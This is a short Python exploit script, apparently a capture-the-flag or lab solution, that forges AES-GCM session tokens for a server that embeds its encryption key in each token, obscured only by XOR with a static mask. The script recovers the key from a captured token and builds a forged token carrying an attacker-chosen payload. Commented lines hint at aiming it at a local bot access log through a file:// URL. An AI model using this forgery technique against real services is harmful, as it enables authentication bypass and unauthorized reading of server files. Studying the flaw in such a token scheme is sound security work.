from base64 import urlsafe_b64decode, urlsafe_b64encode
from Crypto.Cipher import AES
import json, os

# === CONFIGURATION ===
# Paste a valid token here (from the server)
# original_token = "4jv34LDFS0Cah8r-Bd6jqYDD2W-vqfSHl9fScqSQblZBlh9gM6vX93Kk8-RCTQnsFCIrOmMzLT731Xr8p1HBDfzx8vvUWSweL5f1s1MInOA2wyILjEypOmMwR0VYLrkZPi4dIVJdpZnqqi9CU3u7lJIoo7TlqMHoI4NSZg"

# The known static mask
mask = b"my-static-mask-32-bytes"

new_payload = {
   "visited": "https://example.com",
    "browser": "firefox"
}

def pad_b64(s: str) -> str:
    return s + "=" * (-len(s) % 4)

def extract_key_from_token(token: str, mask: bytes) -> bytes:
    buf = urlsafe_b64decode(token + "=" * (-len(token) % 4))
    obf_key = buf[-32:]
    key = bytes([b ^ mask[i % len(mask)] for i, b in enumerate(obf_key)])
    return key

def forge_token(aes_key: bytes, mask: bytes, payload: dict) -> str:
    iv = os.urandom(12)
    obf_key = bytes([b ^ mask[i % len(mask)] for i, b in enumerate(aes_key)])
    
    cipher = AES.new(aes_key, AES.MODE_GCM, nonce=iv)
    plaintext = json.dumps(payload).encode()
    ciphertext, tag = cipher.encrypt_and_digest(plaintext)
    
    forged_token = iv + ciphertext + tag + obf_key
    return urlsafe_b64encode(forged_token).rstrip(b"=").decode()

# aes_key = extract_key_from_token(original_token, mask)
# print(f"🔥 AES key: '{aes_key.hex()}'")
# forged = forge_token(aes_key, mask, new_payload)
# print(f"🔥 Payload: 'file:///var/log/bot/access'")
# print(f"🔥 Forged token: '{forged}'" )
